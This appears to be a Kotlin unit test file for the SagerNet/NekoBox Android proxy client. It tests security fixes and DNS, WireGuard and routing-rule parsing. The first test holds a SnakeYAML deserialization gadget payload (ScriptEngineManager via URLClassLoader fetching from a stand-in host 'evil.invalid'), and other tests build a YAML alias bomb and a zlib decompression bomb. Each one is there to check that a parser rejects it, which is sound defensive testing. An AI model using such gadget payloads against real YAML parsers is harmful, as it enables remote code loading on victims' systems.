package io.nekohasekai.sagernet

import io.nekohasekai.sagernet.bg.SubscriptionUpdater
import io.nekohasekai.sagernet.database.ProxyEntity
import io.nekohasekai.sagernet.database.preference.KeyValuePair
import io.nekohasekai.sagernet.fmt.TypeMap
import io.nekohasekai.sagernet.fmt.parseSingBoxDnsServer
import io.nekohasekai.sagernet.fmt.wireguard.WireGuardBean
import io.nekohasekai.sagernet.fmt.wireguard.buildSingBoxEndpointWireguardBean
import io.nekohasekai.sagernet.fmt.wireguard.parseReservedBytes
import io.nekohasekai.sagernet.group.RawUpdater
import moe.matsuri.nb4a.SingBoxOptions
import moe.matsuri.nb4a.checkEmpty
import moe.matsuri.nb4a.makeSingBoxRule
import moe.matsuri.nb4a.utils.Util
import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test
import org.yaml.snakeyaml.error.YAMLException
import java.util.zip.Deflater

class P0FixesUnitTest {

    @Test
    fun clashYamlSafeConstructorBlocksArbitraryClassTags() {
        val payload = """
            proxies:
              - !!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://evil.invalid/"]]]]
        """.trimIndent()
        try {
            RawUpdater.parseClashYaml(payload)
            fail("Expected SafeConstructor to reject !! gadget tag")
        } catch (_: YAMLException) {
            // Expected
        }
    }

    @Test
    fun clashYamlSafeConstructorAllowsStrTagAndStandardMap() {
        val payload = """
            proxies:
              - name: test-node
                type: trojan
                server: example.com
                port: 443
                password: !<str> 123456
        """.trimIndent()
        val parsed = RawUpdater.parseClashYaml(payload)
        assertNotNull(parsed)
        val proxies = parsed!!["proxies"] as List<*>
        val node = proxies[0] as Map<*, *>
        assertEquals("123456", node["password"])
    }

    @Test
    fun clashYamlSafeConstructorBlocksAliasBomb() {
        val sb = StringBuilder("a: &a [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]\nproxies:\n")
        repeat(60) { i ->
            sb.append("  k").append(i).append(": *a\n")
        }
        try {
            RawUpdater.parseClashYaml(sb.toString())
            fail("Expected LoaderOptions maxAliasesForCollections to reject alias bomb")
        } catch (_: YAMLException) {
            // Expected
        }
    }

    @Test
    fun zlibRoundTripAndBombLimit() {
        // Tiny & empty inputs previously failed with fixed input.size * 4 buffer
        for (sample in listOf(ByteArray(0), byteArrayOf(42), "Привет мир 🚀".toByteArray(Charsets.UTF_8))) {
            val compressed = Util.zlibCompress(sample, Deflater.DEFAULT_COMPRESSION)
            val decompressed = Util.zlibDecompress(compressed)
            assertArrayEquals(sample, decompressed)
        }

        // Bomb limit enforcement
        val largeZero = ByteArray(256 * 1024)
        val bomb = Util.zlibCompress(largeZero, Deflater.BEST_COMPRESSION)
        try {
            Util.zlibDecompress(bomb, maxOutputBytes = 4096)
            fail("Expected zlibDecompress to reject payload exceeding maxOutputBytes")
        } catch (_: IllegalArgumentException) {
            // Expected
        }
    }

    @Test
    fun keyValuePairStringSetHandlesUtf8NonAscii() {
        val expected = setOf("ascii", "Привет мир", "中文测试", "🚀emoji🔑", "")
        val pair = KeyValuePair("test_set").put(expected)
        assertEquals(expected, pair.stringSet)
    }

    @Test
    fun singBoxRulePreservesGeositeWhenIpRulesAlsoPresent() {
        val rule = SingBoxOptions.Rule_DefaultOptions()
        rule.makeSingBoxRule(listOf("geosite:cn", "full:example.com"), isIP = false)
        rule.makeSingBoxRule(listOf("geoip:cn", "1.1.1.1/32"), isIP = true)

        assertEquals(listOf("geosite:cn", "geoip:cn"), rule.rule_set)
        assertEquals(listOf("example.com"), rule.domain)
        assertEquals(listOf("1.1.1.1/32"), rule.ip_cidr)
        assertFalse(rule.checkEmpty())
    }

    @Test
    fun singBoxRuleCheckEmptyRecognizesPrivateIpAndMetadataFields() {
        val privateRule = SingBoxOptions.Rule_DefaultOptions()
        privateRule.makeSingBoxRule(listOf("geoip:private"), isIP = true)
        assertTrue(privateRule.ip_is_private == true)
        assertFalse(privateRule.checkEmpty())

        val protoRule = SingBoxOptions.Rule_DefaultOptions().apply {
            protocol = listOf("bittorrent")
        }
        assertFalse(protoRule.checkEmpty())

        val srcPortRule = SingBoxOptions.Rule_DefaultOptions().apply {
            source_port = listOf(53)
        }
        assertFalse(srcPortRule.checkEmpty())
    }

    @Test
    fun typeMapRegistersShadowTls() {
        assertEquals(ProxyEntity.TYPE_SHADOWTLS, TypeMap["shadowtls"])
        assertEquals("shadowtls", TypeMap.reversed[ProxyEntity.TYPE_SHADOWTLS])
    }

    @Test
    fun subscriptionUpdaterMinInitDelayMathIsCorrect() {
        val now = 1_700_000_000L
        // Fresh subscription updated just now with 60-minute interval -> 3600s delay
        assertEquals(
            3600L,
            SubscriptionUpdater.computeMinInitDelaySeconds(now, listOf(now to 60L))
        )
        // Overdue subscription (updated 2 hours ago, 60-min interval) -> 0s (run immediately)
        assertEquals(
            0L,
            SubscriptionUpdater.computeMinInitDelaySeconds(now, listOf((now - 7200L) to 60L))
        )
        // Mixed: one due in 600s, one due in 3600s -> 600s
        assertEquals(
            600L,
            SubscriptionUpdater.computeMinInitDelaySeconds(
                now,
                listOf((now - 3000L) to 60L, now to 60L)
            )
        )
    }

    @Test
    fun parseSingBoxDnsServerProducesTypedV114Schema() {
        val doh = parseSingBoxDnsServer(
            raw = "https://dns.google/dns-query",
            tag = "dns-remote",
            detour = "proxy",
            domainResolver = "dns-direct"
        )
        assertEquals("https", doh.type)
        assertEquals("dns.google", doh.server)
        assertEquals("/dns-query", doh.path)
        assertEquals("proxy", doh.detour)
        assertEquals("dns-direct", doh.domain_resolver)

        val dohIp = parseSingBoxDnsServer(
            raw = "https://223.5.5.5/dns-query",
            tag = "dns-direct",
            detour = null,
            domainResolver = "dns-local"
        )
        assertEquals("https", dohIp.type)
        assertEquals("223.5.5.5", dohIp.server)
        assertEquals(null, dohIp.detour)
        assertEquals(null, dohIp.domain_resolver) // IP server needs no domain_resolver

        val udp = parseSingBoxDnsServer("8.8.8.8:5353", tag = "dns-direct")
        assertEquals("udp", udp.type)
        assertEquals("8.8.8.8", udp.server)
        assertEquals(5353, udp.server_port)

        val local = parseSingBoxDnsServer("local", tag = "dns-local", detour = "direct")
        assertEquals("local", local.type)
        assertEquals(null, local.detour)

        val dhcpAuto = parseSingBoxDnsServer("dhcp://auto", tag = "dns-dhcp")
        assertEquals("dhcp", dhcpAuto.type)
        assertEquals(null, dhcpAuto.interface_)

        val dhcpIface = parseSingBoxDnsServer("dhcp://wlan0", tag = "dns-dhcp")
        assertEquals("dhcp", dhcpIface.type)
        assertEquals("wlan0", dhcpIface.interface_)
    }

    @Test
    fun wireGuardEndpointProducesV114PeersAndReservedBytes() {
        assertEquals(listOf(1, 2, 3), parseReservedBytes("1, 2, 3"))
        assertEquals(listOf(1, 2, 3), parseReservedBytes("[1,2,3]"))
        assertEquals(listOf(1, 2, 3), parseReservedBytes("AQID"))

        val bean = WireGuardBean().apply {
            serverAddress = "1.2.3.4"
            serverPort = 51820
            localAddress = "10.0.0.2/32\nfd00::2/128"
            privateKey = "priv"
            peerPublicKey = "pub"
            reserved = "1,2,3"
            mtu = 1408
        }
        val ep = buildSingBoxEndpointWireguardBean(bean)
        assertEquals("wireguard", ep.type)
        assertEquals(listOf("10.0.0.2/32", "fd00::2/128"), ep.address)
        assertEquals(1, ep.peers.size)
        assertEquals("1.2.3.4", ep.peers[0].address)
        assertEquals(51820, ep.peers[0].port)
        assertEquals(listOf("0.0.0.0/0", "::/0"), ep.peers[0].allowed_ips)
        assertEquals(listOf(1, 2, 3), ep.peers[0].reserved)
    }
}
